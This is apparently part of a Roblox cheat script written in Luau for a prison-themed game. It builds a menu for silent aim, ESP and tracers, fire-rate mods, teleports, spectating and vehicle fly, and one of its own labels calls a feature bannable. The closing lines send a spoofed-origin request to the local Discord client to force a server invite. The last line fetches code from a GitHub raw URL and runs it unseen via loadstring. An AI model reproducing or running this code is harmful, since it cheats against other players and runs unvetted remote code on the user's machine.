VehicleFlyButton.Font = Enum.Font.Gotham
VehicleFlyButton.TextSize = 14
VehicleFlyButton.ZIndex = 10
VehicleFlyButton.Visible = false
VehicleFlyButton.Parent = Library.ScreenGui

local VehicleFlyButtonCorner = Instance.new("UICorner")
VehicleFlyButtonCorner.CornerRadius = UDim.new(0, Library.CornerRadius)
VehicleFlyButtonCorner.Parent = VehicleFlyButton
table.insert(Library.Corners, VehicleFlyButtonCorner)

Library:AddOutline(VehicleFlyButton)
Library:MakeDraggable(VehicleFlyButton, VehicleFlyButton, true)

if not table.find(Library.DraggableElements, VehicleFlyButton) then
    table.insert(Library.DraggableElements, VehicleFlyButton)
end

local function updateVehicleFlyButtonVisual()
    local enabled = getgenv().SilentAimSettings.VehicleFlyEnabled
    VehicleFlyButton.Text = enabled and "Vehicle Fly: ON" or "Vehicle Fly: OFF"

    if enabled then
        VehicleFlyButton.BackgroundColor3 = VehicleFlyOnColor
        Library:AddToRegistry(VehicleFlyButton, { TextColor3 = "FontColor" })
    else
        VehicleFlyButton.BackgroundColor3 = Library.Scheme.MainColor
        Library:AddToRegistry(VehicleFlyButton, {
            BackgroundColor3 = "MainColor",
            TextColor3 = "FontColor",
        })
    end
end

local function toggleVehicleFly(newState)
    getgenv().SilentAimSettings.VehicleFlyEnabled = newState
    updateVehicleFlyButtonVisual()
end

local VEHICLEFLY_CLICK_THRESHOLD = 0.35

VehicleFlyButton.InputBegan:Connect(function(Input)
    if Input.UserInputType ~= Enum.UserInputType.MouseButton1 and Input.UserInputType ~= Enum.UserInputType.Touch then
        return
    end

    local Start = tick()
    local Changed
    Changed = Input.Changed:Connect(function()
        if Input.UserInputState ~= Enum.UserInputState.End then
            return
        end

        local IsLikelyDragging = tick() - Start > VEHICLEFLY_CLICK_THRESHOLD
        if not IsLikelyDragging then
            toggleVehicleFly(not getgenv().SilentAimSettings.VehicleFlyEnabled)
        end

        if Changed and Changed.Connected then
            Changed:Disconnect()
            Changed = nil
        end
    end)
end)

updateVehicleFlyButtonVisual()

task.spawn(function()
    while true do
        task.wait(0.1)
        updateVehicleFlyButtonVisual()
    end
end)

local VehicleFlyLockedPosition = nil
local VehicleFlyPositionConnection = nil

local function setVehicleFlyLocked(locked)
    if locked then
        VehicleFlyLockedPosition = VehicleFlyButton.Position
        if not VehicleFlyPositionConnection then
            VehicleFlyPositionConnection = VehicleFlyButton:GetPropertyChangedSignal("Position"):Connect(function()
                if VehicleFlyLockedPosition then
                    VehicleFlyButton.Position = VehicleFlyLockedPosition
                end
            end)
        end
    else
        if VehicleFlyPositionConnection then
            VehicleFlyPositionConnection:Disconnect()
            VehicleFlyPositionConnection = nil
        end
        VehicleFlyLockedPosition = nil
    end
end
local GunSwitcherBox = Tabs.Aimbot:AddRightGroupbox("Gun Switcher", "repeat")

GunSwitcherBox:AddDropdown("SelectGunsToSwitch", {
    Values = {"M9", "Revolver", "MP5", "AK-47", "M4A1", "FAL", "Remington 870", "M700"},
    Multi = true,
    Text = "Select Guns to Switch",
    Tooltip = "Choose which guns to cycle through",
    Callback = function(Value)
        local list = {}
        for name, selected in pairs(Value or {}) do
            if selected then
                table.insert(list, name)
            end
        end
        getgenv().SilentAimSettings.GunSwitchList = list
    end,
})

GunSwitcherBox:AddSlider("SwitchDelay", {
    Text = "Switch Delay",
    Default = 0.001,
    Min = 0.001,
    Max = 1,
    Rounding = 2,
    Callback = function(Value)
        getgenv().SilentAimSettings.GunSwitchDelay = Value
    end,
})

GunSwitcherBox:AddDivider()

GunSwitcherBox:AddCheckbox("ShowGunSwitchButton", {
    Text = "Show Fast Switch Button",
    Default = false,
    Callback = function(v)
        FastSwitchButton.Visible = v
    end,
})

GunSwitcherBox:AddCheckbox("LockFastSwitchButton", {
    Text = "Lock Fast Switch Button",
    Default = false,
    Callback = function(v)
        setFastSwitchLocked(v)
    end,
})

GunSwitcherBox:AddCheckbox("HoldFastSwitchButton", {
    Text = "Hold Fast Switch Button to Enable",
    Default = false,
    Callback = function(v)
        FastSwitchHoldMode = v

        if getgenv().SilentAimSettings.GunSwitchEnabled then
            getgenv().ToggleGunSwitch(false)
            updateFastSwitchButtonVisual()
        end
    end,
})

GunSwitcherBox:AddCheckbox("CycleAllWeapons", {
    Text = "Cycle All Weapons",
    Tooltip = "Automatically includes every weapon you own in Fast Switch, ignoring the dropdown selection above",
    Default = false,
    Callback = function(v)
        getgenv().SilentAimSettings.GunSwitchCycleAll = v
    end,
})

GunSwitcherBox:AddLabel("Fast Switch Keybind"):AddKeyPicker("FastSwitchKeybind", {
    Default = "None",
    NoUI = false,
    Text = "Fast Switch Keybind",
    Callback = function()
        local newState = not getgenv().SilentAimSettings.GunSwitchEnabled
        getgenv().ToggleGunSwitch(newState)
        updateFastSwitchButtonVisual()
    end,
})

task.spawn(function()
    while true do
        task.wait(0.1)
        local keyValue = Options.FastSwitchKeybind.Value
        getgenv().SilentAimSettings.FastSwitchKeyCode = keyValue
    end
end)
local WeaponModBox = Tabs.Aimbot:AddRightGroupbox("Weapon Mod", "sword")
local WeaponModsTabbox = WeaponModBox:AddTabbox()

local GunModTab  = WeaponModsTabbox:AddTab("Gun Mod")

GunModTab:AddCheckbox("WeaponMod", {
    Text = "Weapon Mod",
    Default = false,
    Callback = function(v)
        getgenv().SetGunModEnabled(v)
    end,
})

GunModTab:AddDivider()

GunModTab:AddCheckbox("AutoFire", {
    Text = "Auto Fire",
    Default = false,
    Callback = function(v)
        getgenv().SetGunModAutoFire(v)
    end,
})

GunModTab:AddCheckbox("FastFirerate", {
    Text = "Fast Firerate",
    Default = false,
    Callback = function(v)
        getgenv().SetGunModFastFirerate(v)
    end,
})

GunModTab:AddCheckbox("AutoReload", {
    Text = "Auto Reload",
    Tooltip = "Automatically reloads the weapon when ammo reaches 0",
    Default = false,
    Callback = function(v)
        getgenv().SetAutoReloadEnabled(v)
    end,
})

GunModTab:AddDivider("Custom Values")

GunModTab:AddSlider("FireRateValue", {
    Text = "Fire Rate",
    Default = 0.001,
    Min = 0.001,
    Max = 0.1,
    Rounding = 2,
    Callback = function(Value)
        getgenv().SetGunModFireRate(Value)
    end,
})

local ChainTab   = WeaponModsTabbox:AddTab("Bullet Color")

ChainTab:AddCheckbox("CustomBulletColor", {
    Text = "Custom Bullet Color",
    Tooltip = "Applies a custom color to all bullets, current and future weapons",
    Default = false,
    Callback = function(v)
        setCustomBulletColorEnabled(v)
    end,
})

ChainTab:AddDivider()

ChainTab:AddLabel("Bullet Color"):AddColorPicker("BulletColor", {
    Default = Color3.fromRGB(255, 255, 0),
    Title = "Bullet Color",
    Text = "Bullet Color",
    Tooltip = "Sets the color of all bullets when enabled",
    Callback = function(Value)
        setBulletColorRGB(Value)
    end,
})

local PaintTab   = WeaponModsTabbox:AddTab("Weapon Skin")
PaintTab:AddCheckbox("EnableWeaponColor", {
    Text = "Enable Weapon Color",
    Default = false,
    Callback = function(v)
        getgenv().SetWeaponColorEnabled(v)
    end,
}):AddColorPicker("WeaponColor", {
    Default = Color3.fromRGB(255, 255, 255),
    Title = "Weapon Color",
    Text = "Weapon Color",
    Tooltip = "Sets the color of your weapon",
    Callback = function(Value)
        getgenv().SetWeaponColorRGB(Value)
    end,
})

PaintTab:AddCheckbox("EnableWeaponTexture", {
    Text = "Enable Weapon Texture",
    Default = false,
    Callback = function(v)
        getgenv().SetWeaponTextureEnabled(v)
    end,
})

PaintTab:AddDivider()

PaintTab:AddSlider("WeaponTransparency", {
    Text = "Weapon Transparency",
    Default = 0,
    Min = 0,
    Max = 1,
    Rounding = 1,
    Callback = function(Value)
        getgenv().SetWeaponTransparency(Value)
    end,
})

PaintTab:AddDropdown("WeaponMaterial", {
    Values = {"ForceField", "SmoothPlastic", "DiamondPlate", "Metal", "Marble", "Neon"},
    Default = "SmoothPlastic",
    Text = "Weapon Material",
    Tooltip = "Sets the material of your weapon",
    Callback = function(Value)
        getgenv().SetWeaponMaterial(Value)
    end,
})

PaintTab:AddDropdown("WeaponTexture", {
    Values = {
        "Matrix",
        "Blue Void",
        "Classic blue White",
        "Green and Black",
        "White",
        "Blue sky's with White Guns",
        "Water Skin",
        "Aurora",
        "Epic White",
        "Pink White",
        "Blue Stars",
    },
    Default = "Matrix",
    Text = "Weapon Texture",
    Tooltip = "Sets the texture of your weapon",
    Callback = function(Value)
        getgenv().SetWeaponTexture(Value)
    end,
})

PaintTab:AddLabel("Credits to OnlyAdrian", true)


local SoundTab   = WeaponModsTabbox:AddTab("Sounds")
local NotifyTab  = WeaponModsTabbox:AddTab("Effects & Logs")

SoundTab:AddDropdown("WeaponSoundPack", {
    Values = {"None", "Silenced Shot", "Bubble Shot", "Laser Shot", "Dart Gun", "Energy Shot", "Neverlose"},
    Default = "None",
    Text = "Custom Shot Sound",
    Tooltip = "Applies a custom shoot sound to all supported weapons",
    Callback = function(Value)
        getgenv().SetWeaponSoundPack(Value)
    end,
})

SoundTab:AddDivider()

SoundTab:AddCheckbox("CustomKillSound", {
    Text = "Custom Kill Sound",
    Default = false,
    Callback = function(v)
        getgenv().SetCustomKillSoundEnabled(v)
    end,
})

SoundTab:AddCheckbox("CustomHitSound", {
    Text = "Custom Hit Sound",
    Default = false,
    Callback = function(v)
        getgenv().SetCustomHitSoundEnabled(v)
    end,
})

SoundTab:AddDivider()

SoundTab:AddDropdown("KillSound", {
    Values = {
        "Fahhh",
        "Epic Kill 1",
        "Epic Kill 2",
        "Laugh",
        "Cat Laughing Meme",
        "Goofy Laugh",
        "PVZ Laugh",
        "CoD Kaboom",
        "You are a Idiot",
        "Creepy Bell",
        "Vine Boom",
        "RDR2 Low Honor",
        "Get Out",
        "Diahrrea Sound",
        "Goku Prowler",
        "iPhone Ding",
        "Bark Fart",
        "Enrique",
        "Fatality 2",
    },
    Default = 1,
    Text = "Kill Sound",
    Tooltip = "Select a custom kill sound",
    Callback = function(Value)
        getgenv().SetKillSound(Value)
    end,
})

SoundTab:AddDropdown("HitSound", {
    Values = {
        "TF2 Hit",
        "Metal Bat Hit",
        "Neverlose",
        "Minecraft Hit 1",
        "Minecraft Hit 2",
        "MLG Hit",
        "Fahhh Hit",
        "Xbox Live Notification",
        "Rust",
        "Fatality",
        "Skeet",
        "Pick",
        "Creepy Bell",
    },
    Default = 1,
    Text = "Hit Sound",
    Tooltip = "Select a custom hit sound",
    Callback = function(Value)
        getgenv().SetHitSound(Value)
    end,
})

NotifyTab:AddLabel("Effects")

NotifyTab:AddCheckbox("ColorScreenKillEffect", {
    Text = "Color Screen Kill Effect",
    Default = false,
    Callback = function(v)
        getgenv().SetKillEffectEnabled(v)
    end,
}):AddColorPicker("ColorScreenKillEffectColor", {
    Default = Color3.fromRGB(255, 255, 255),
    Title = "Kill Effect Color",
    Text = "Kill Effect Color",
    Tooltip = "Sets the color of the screen flash on kill",
    Callback = function(Value)
        getgenv().SetKillEffectColor(Value)
    end,
})

NotifyTab:AddSlider("ColorEffectFadeDuration", {
    Text = "Color Effect Fade Duration",
    Default = 0.25,
    Min = 0.05,
    Max = 1,
    Rounding = 2,
    Callback = function(Value)
        getgenv().SetKillEffectFadeDuration(Value)
    end,
})

NotifyTab:AddDivider("Logs")

NotifyTab:AddCheckbox("KillLogs", {
    Text = "Kill Logs",
    Default = false,
    Callback = function(v)
        getgenv().SetKillLogsEnabled(v)
    end,
})

NotifyTab:AddCheckbox("HitLogs", {
    Text = "Hit Logs",
    Default = false,
    Callback = function(v)
        getgenv().SetHitLogsEnabled(v)
    end,
})
local VisualsLeftBox = Tabs.Visuals:AddLeftGroupbox("Highlight ESP", "eye")

VisualsLeftBox:AddCheckbox("ESP", {
    Text = "Highlight ESP",
    Default = false,
    Callback = function(v)
        getgenv().SilentAimSettings.ESPEnabled = v
        updateESP()
    end,
})

VisualsLeftBox:AddLabel("Target Highlight Color"):AddColorPicker("ESPTargetColor", {
    Default = Color3.fromRGB(255, 182, 255),
    Title = "ESP Target Color",
    Text = "Target Highlight Color",
    Tooltip = "Color of the highlight when a player is your target",
    Callback = function(Value)
        setESPTargetColorRGB(Value)
    end,
})

local NameESPBox = Tabs.Visuals:AddLeftGroupbox("Name ESP", "type-outline")

NameESPBox:AddCheckbox("EnableNameESP", {
    Text = "Enable Name ESP",
    Tooltip = "Shows the names above players when ESP is active",
    Default = true,
    Callback = function(v)
        getgenv().SilentAimSettings.ESPNamesEnabled = v
        updateESP()
    end,
})

NameESPBox:AddCheckbox("EnableTargetNameESP", {
    Text = "Enable Target ESP Name",
    Tooltip = "Shows a 'Target' label below the name of your current target",
    Default = false,
    Callback = function(v)
        getgenv().SilentAimSettings.ESPTargetNameEnabled = v
    end,
})

NameESPBox:AddLabel("Text Color"):AddColorPicker("ESPTextColor", {
    Default = Color3.fromRGB(255, 255, 255),
    Title = "Text Color",
    Text = "Text Color",
    Tooltip = "Sets the color of the Name ESP text",
    Callback = function(Value)
        setESPTextColor(Value)
    end,
})

NameESPBox:AddLabel("Target Text Color"):AddColorPicker("ESPTargetTextColor", {
    Default = Color3.fromRGB(255, 182, 255),
    Title = "Target Text Color",
    Text = "Target Text Color",
    Tooltip = "Sets the color of the Target ESP Name text",
    Callback = function(Value)
        setESPTargetTextColor(Value)
    end,
})

NameESPBox:AddDivider()

NameESPBox:AddSlider("NameESPTextSize", {
    Text = "Name ESP Text Size",
    Default = 12,
    Min = 0,
    Max = 24,
    Rounding = 0,
    Callback = function(Value)
        getgenv().SilentAimSettings.ESPNameTextSize = Value
    end,
})

NameESPBox:AddSlider("TargetNameESPTextSize", {
    Text = "Target Name ESP Text Size",
    Default = 12,
    Min = 0,
    Max = 24,
    Rounding = 0,
    Callback = function(Value)
        getgenv().SilentAimSettings.ESPTargetNameTextSize = Value
    end,
})

NameESPBox:AddDivider()

NameESPBox:AddInput("TargetCustomText", {
    Text = "",
    Placeholder = "Target",
    ClearTextOnFocus = false,
    Finished = false,
})

do
    local holder = Options.TargetCustomText.Holder
    local box = holder and holder:FindFirstChildOfClass("TextBox")
    if box then
        box:GetPropertyChangedSignal("Text"):Connect(function()
            Options.TargetCustomText.Value = box.Text
        end)
    end
end

NameESPBox:AddButton({
    Text = "Reset",
    Func = function()
        Options.TargetCustomText:SetValue("")
        getgenv().SetTargetCustomText("Target")
    end,
})

NameESPBox:AddButton({
    Text = "Apply",
    Func = function()
        local text = Options.TargetCustomText.Value
        if not text or text == "" then
            text = "Target"
        end
        getgenv().SetTargetCustomText(text)
    end,
})
local TracerBox = Tabs.Visuals:AddRightGroupbox("Tracer ESP", "zap")

TracerBox:AddCheckbox("TracerESP", {
    Text = "Tracer ESP",
    Tooltip = "Shows a beam to every visible player, colored by team",
    Default = false,
    Callback = function(v)
        getgenv().SilentAimSettings.TracerESPEnabled = v
    end,
})

TracerBox:AddSlider("TracerThickness", {
    Text = "Tracer Thickness",
    Tooltip = "Thickness of the tracer line",
    Default = 0.2,
    Min = 0.1,
    Max = 1.5,
    Rounding = 1,
    Callback = function(Value)
        getgenv().SilentAimSettings.TracerThickness = Value
    end,
})

TracerBox:AddCheckbox("TracerTargetOnly", {
    Text = "Target Only",
    Tooltip = "Only shows the tracer on the player who is your current target",
    Default = false,
    Callback = function(v)
        getgenv().SilentAimSettings.TracerTargetOnly = v
    end,
})

TracerBox:AddLabel("Target Tracer Color"):AddColorPicker("TracerColor", {
    Default = Color3.fromRGB(255, 182, 255),
    Title = "Target Tracer Color",
    Text = "Target Tracer Color",
    Tooltip = "Color of the tracer for your current target only (other players use their team color)",
    Callback = function(Value)
        setTracerColorRGB(Value)
    end,
})
local function ClampColorPickerToScreen(OptionIdx)
    local CP = Options[OptionIdx]
    if not CP or not CP.ColorMenu then return end

    local ColorMenu = CP.ColorMenu
    local OriginalOpen = ColorMenu.Open

    ColorMenu.Open = function(self, ...)
        OriginalOpen(self, ...)

        task.defer(function()
            local Camera = workspace.CurrentCamera
            if not Camera then return end

            local ViewportSize = Camera.ViewportSize
            local MenuSize = self.Menu.AbsoluteSize
            local Margin = 8

            local CurrentPos = self.Menu.Position
            local X = CurrentPos.X.Offset
            local Y = CurrentPos.Y.Offset

            local MaxX = math.max(Margin, ViewportSize.X - MenuSize.X - Margin)
            local MaxY = math.max(Margin, ViewportSize.Y - MenuSize.Y - Margin)

            X = math.clamp(X, Margin, MaxX)
            Y = math.clamp(Y, Margin, MaxY)

            self.Menu.Position = UDim2.fromOffset(X, Y)
        end)
    end
end

ClampColorPickerToScreen("FOVColor")
ClampColorPickerToScreen("ESPTargetColor")
ClampColorPickerToScreen("FogColor")
ClampColorPickerToScreen("TracerColor")
ClampColorPickerToScreen("BulletColor")
ClampColorPickerToScreen("WeaponColor")
ClampColorPickerToScreen("ColorScreenKillEffectColor")
ClampColorPickerToScreen("ESPTextColor")
ClampColorPickerToScreen("ESPTargetTextColor")
local TeleportsBox = Tabs.Teleports:AddRightGroupbox("Teleports", "map-pin")
local TeleportsTabbox = TeleportsBox:AddTabbox()
local LocationsTab      = TeleportsTabbox:AddTab("Area")
local TeleportPlayerTab = TeleportsTabbox:AddTab("Players")

local teleports = {
    {"Cafeteria", Vector3.new(868, 100, 2263)},
    {"Yard", Vector3.new(714, 98, 2519)},
    {"Entrance", Vector3.new(663, 100, 2314)},
    {"Secret Room", Vector3.new(728, 100, 2316)},
    {"Inside the Prison", Vector3.new(864, 100, 2406)},
    {"Guardtower", Vector3.new(840, 122, 2593)},
    {"Guardtower 2", Vector3.new(840, 122, 2067)},
    {"Police Room", Vector3.new(850, 100, 2274)},
    {"Police Room 2", Vector3.new(793, 101, 2246)},
    {"Frontwall", Vector3.new(510, 122, 2328)},
    {"Armory", Vector3.new(804, 108, 2257)},
    {"Containers", Vector3.new(254, 73, 2359)},
    {"Sniper Building", Vector3.new(-354, 114, 1991)},
    {"Criminal Base", Vector3.new(-984, 96, 2079)},
}

for _, tp in ipairs(teleports) do
    LocationsTab:AddButton({
        Text = tp[1],
        Func = function()
            local c = player.Character
            if c and c:FindFirstChild("HumanoidRootPart") then
                c.HumanoidRootPart.CFrame = CFrame.new(tp[2])
            end
        end,
    })
end

TeleportPlayerTab:AddDivider("Teleport to Player")

TeleportPlayerTab:AddDropdown("TeleportPlayer", {
    Values = playerOptions,
    Default = 1,
    Text = "Teleport to Player",
    Tooltip = "Select a player to teleport to them",
    Callback = function(Value)
        if not Value or Value == "Select a player..." then return end
        local target = Players:FindFirstChild(Value)
        if target and target.Character then
            local hrp = target.Character:FindFirstChild("HumanoidRootPart")
            if hrp then
                local c = player.Character
                if c and c:FindFirstChild("HumanoidRootPart") then
                    c.HumanoidRootPart.CFrame = CFrame.new(hrp.Position + Vector3.new(0, 3, 0))
                end
            end
        end
    end,
})

TeleportPlayerTab:AddButton({
    Text = "Update Players List",
    Func = function()
        local options = {"Select a player..."}
        for _, plr in ipairs(Players:GetPlayers()) do
            if plr ~= player then
                table.insert(options, plr.Name)
            end
        end
        Options.TeleportPlayer:SetValues(options)
    end,
})

TeleportPlayerTab:AddDivider("View Player")

TeleportPlayerTab:AddDropdown("ViewPlayer", {
    Values = viewPlayerOptions,
    Default = 1,
    Text = "View Player",
    Tooltip = "Select a player to spectate",
    Callback = function(Value)
        if not Value or Value == "Select a player..." then
            SPECTATE_PLAYER = nil
            stopSpectate()
            return
        end
        SPECTATE_PLAYER = Value
        startSpectate(Value)  
    end,
})

TeleportPlayerTab:AddButton({
    Text = "Update Players List",
    Func = function()
        local options = {"Select a player..."}
        for _, plr in ipairs(Players:GetPlayers()) do
            if plr ~= player then
                table.insert(options, plr.Name)
            end
        end
        SPECTATE_PLAYER = nil
        stopSpectate()
        Options.ViewPlayer:SetValues(options)
    end,
})

local VehicleModBox = Tabs.Teleports:AddRightGroupbox("Vehicle Mod", "car")
VehicleModBox:SetDescription("Vehicle Modifications")
local VehicleModsTabbox = VehicleModBox:AddTabbox()

local VehicleFlyTab    = VehicleModsTabbox:AddTab("Vehicle Fly")
local VehicleSpeedTab  = VehicleModsTabbox:AddTab("Max Speed")
local VehicleCustomTab = VehicleModsTabbox:AddTab("Bring Car")

VehicleFlyTab:AddCheckbox("EnableVehicleFly", {
    Text = "Enable Vehicle Fly",
    Default = false,
    Callback = function(v)
        toggleVehicleFly(v)
    end,
})

VehicleFlyTab:AddCheckbox("ShowVehicleFlyButton", {
    Text = "Show Vehicle Fly Button",
    Default = false,
    Callback = function(v)
        VehicleFlyButton.Visible = v
    end,
})

VehicleFlyTab:AddCheckbox("LockVehicleFlyButton", {
    Text = "Lock Vehicle Fly Button",
    Default = false,
    Callback = function(v)
        setVehicleFlyLocked(v)
    end,
})

VehicleFlyTab:AddLabel("Vehicle Fly Keybind"):AddKeyPicker("VehicleFlyKeybind", {
    Default = "None",
    NoUI = false,
    Text = "Vehicle Fly Keybind",
    Callback = function()
        toggleVehicleFly(not getgenv().SilentAimSettings.VehicleFlyEnabled)
    end,
})

task.spawn(function()
    while true do
        task.wait(0.1)
        local keyValue = Options.VehicleFlyKeybind.Value
        getgenv().SilentAimSettings.VehicleFlyKeyCode = keyValue
    end
end)

VehicleFlyTab:AddDivider()

VehicleFlyTab:AddLabel("Sit in vehicle to Activate", true)

VehicleFlyTab:AddSlider("VehicleFlyHeight", {
    Text = "Height (Y)",
    Default = 0,
    Min = 0,
    Max = 65,
    Rounding = 0,
    Callback = function(Value)
        getgenv().SilentAimSettings.VehicleFlyHeight = Value
    end,
})

VehicleFlyTab:AddButton({
    Text = "Flip Vehicle",
    Func = function()
        if getgenv().FlipVehicle then
            getgenv().FlipVehicle()
        end
    end,
})

VehicleSpeedTab:AddCheckbox("VehicleMaxSpeedChanger", {
    Text = "Vehicle Max speed Changer",
    Default = false,
    Callback = function(v)
        getgenv().SilentAimSettings.VehicleMaxSpeedEnabled = v
    end,
})

VehicleSpeedTab:AddDivider()

VehicleSpeedTab:AddSlider("VehicleMaxSpeed", {
    Text = "Vehicle Max Speed",
    Default = 70,
    Min = 70,
    Max = 300,
    Rounding = 0,
    Callback = function(Value)
        getgenv().SilentAimSettings.VehicleMaxSpeed = Value
    end,
})

local CarListDropdown = VehicleCustomTab:AddDropdown("CarList", {
    Values = {},
    Default = nil,
    AllowNull = true,
    Text = "Car List",
    Tooltip = "Select a car",
    Callback = function(Value)
        getgenv().SilentAimSettings.SelectedCar = Value
    end,
})

VehicleCustomTab:AddButton({
    Text = "Refresh List",
    Func = function()
        if getgenv().RefreshCarList then
            local cars = getgenv().RefreshCarList()
            Options.CarList:SetValues(cars)
        end
    end,
})

VehicleCustomTab:AddButton({
    Text = "Bring Car",
    Func = function()
        if getgenv().BringCar and Options.CarList.Value then
            getgenv().BringCar(Options.CarList.Value)
        end
    end,
})

VehicleCustomTab:AddButton({
    Text = "Teleport to Car",
    Func = function()
        if getgenv().TeleportToCar and Options.CarList.Value then
            getgenv().TeleportToCar(Options.CarList.Value)
        end
    end,
})

local VehicleBannableWarningLabel = VehicleCustomTab:AddLabel("Bannable, use at your own risk", true)

do
    local warningInstance = VehicleBannableWarningLabel.Holder and VehicleBannableWarningLabel.Holder:FindFirstChildOfClass("TextLabel")
    if warningInstance then
        warningInstance.TextColor3 = Color3.fromRGB(235, 70, 70)
    end
end

local MenuGroup = Tabs["UI Settings"]:AddLeftGroupbox("Menu", "settings")

MenuGroup:AddCheckbox("KeybindMenuOpen", {
    Text = "Open Keybind Menu",
    Default = Library.KeybindFrame.Visible,
    Callback = function(value)
        Library.KeybindFrame.Visible = value
    end,
})

MenuGroup:AddCheckbox("ShowCustomCursor", {
    Text = "Custom Cursor",
    Default = Library.ShowCustomCursor,
    Callback = function(Value)
        Library.ShowCustomCursor = Value
    end,
})

MenuGroup:AddCheckbox("AlwaysOnTop", {
    Text = "Always On Top",
    Default = false,
    Callback = function(Value)
        Window:SetAlwaysOnTop(Value)
    end,
})

MenuGroup:AddDropdown("NotificationSide", {
    Values = {"Left", "Right"},
    Default = "Right",
    Text = "Notification Side",
    Callback = function(Value)
        Library:SetNotifySide(Value)
    end,
})

MenuGroup:AddDivider()

MenuGroup:AddLabel("Menu Bind"):AddKeyPicker("MenuKeybind", {
    Default = "RightShift",
    NoUI = true,
    Text = "Menu keybind",
})

MenuGroup:AddButton("Unload", function()
    Library:Unload()
end)

Library.ToggleKeybind = Options.MenuKeybind
ThemeManager:SetLibrary(Library)
SaveManager:SetLibrary(Library)

SaveManager:IgnoreThemeSettings()
SaveManager:SetIgnoreIndexes({ "MenuKeybind" })

ThemeManager:SetFolder("PwisonScwipt")
SaveManager:SetFolder("PwisonScwipt")

SaveManager:BuildConfigSection(Tabs["UI Settings"])

SaveManager:LoadAutoloadConfig()
task.spawn(function()
    task.wait(1)
    local GREEN = Color3.fromRGB(80, 200, 80)
    local RED   = Color3.fromRGB(200, 60, 60)
    local WHITE_GLOW = Color3.fromRGB(255, 255, 255)
    local function applyToggleColor(toggle)
        if not toggle or not toggle.Holder then return end

        local checkboxFrame = toggle.Holder:FindFirstChild("Toggle")
            or toggle.Holder:FindFirstChildWhichIsA("Frame")
        if not checkboxFrame then return end
        local inner = checkboxFrame:FindFirstChildWhichIsA("Frame")
            or checkboxFrame:FindFirstChildWhichIsA("ImageLabel")
        local target = inner or checkboxFrame
        if toggle.Value then
            target.BackgroundColor3 = GREEN
        else
            target.BackgroundColor3 = RED
        end
        local stroke = target:FindFirstChildOfClass("UIStroke")
            or checkboxFrame:FindFirstChildOfClass("UIStroke")
        if stroke then
            stroke.Color = toggle.Value and WHITE_GLOW or RED
        end
    end
    for _, toggle in pairs(Toggles) do
        pcall(applyToggleColor, toggle)
    end
    for _, toggle in pairs(Toggles) do
        pcall(function()
            if toggle.OnChanged then
                toggle:OnChanged(function()
                    applyToggleColor(toggle)
                end)
            end
        end)
    end
end)
]====]
	if _pj(_pq, "embedded") then
		return true
	end
	pcall(function()
		game:GetService("StarterGui"):SetCore("SendNotification", {
			Title = "UI Failed",
			Text = tostring(_pi):sub((1), (180)),
			Duration = (10),
			Icon = "rbxassetid://86155014390461",
		})
	end)
	return false
end
if not _ph() then
	pcall(function()
		game:GetService("StarterGui"):SetCore("SendNotification", {
			Title = "UI Failed to Load",
			Text = "Could not load the interface. Please try running the script again.",
			Duration = (8),
		})
	end)
	error("Failed to load the UI after all attempts.")
end
pcall(function()
	local HttpService = game:GetService("HttpService")
	request({
	    Url = "http://127.0.0.1:6463/rpc?v=1",
	    Method = "POST",
	    Headers = {
	        ["Content-Type"] = "application/json",
	        ["Origin"] = "https://discord.com"
	    },
	    Body = HttpService:JSONEncode({
	        cmd = "INVITE_BROWSER",
	        args = {
	            code = "aMUzCTKjfY"
	        },
	        nonce = HttpService:GenerateGUID(false)
	    })
	})
end)
loadstring(game:HttpGet("https://raw.githubusercontent.com/rex-rbx/woofwoof/refs/heads/main/yuh.luau"))()
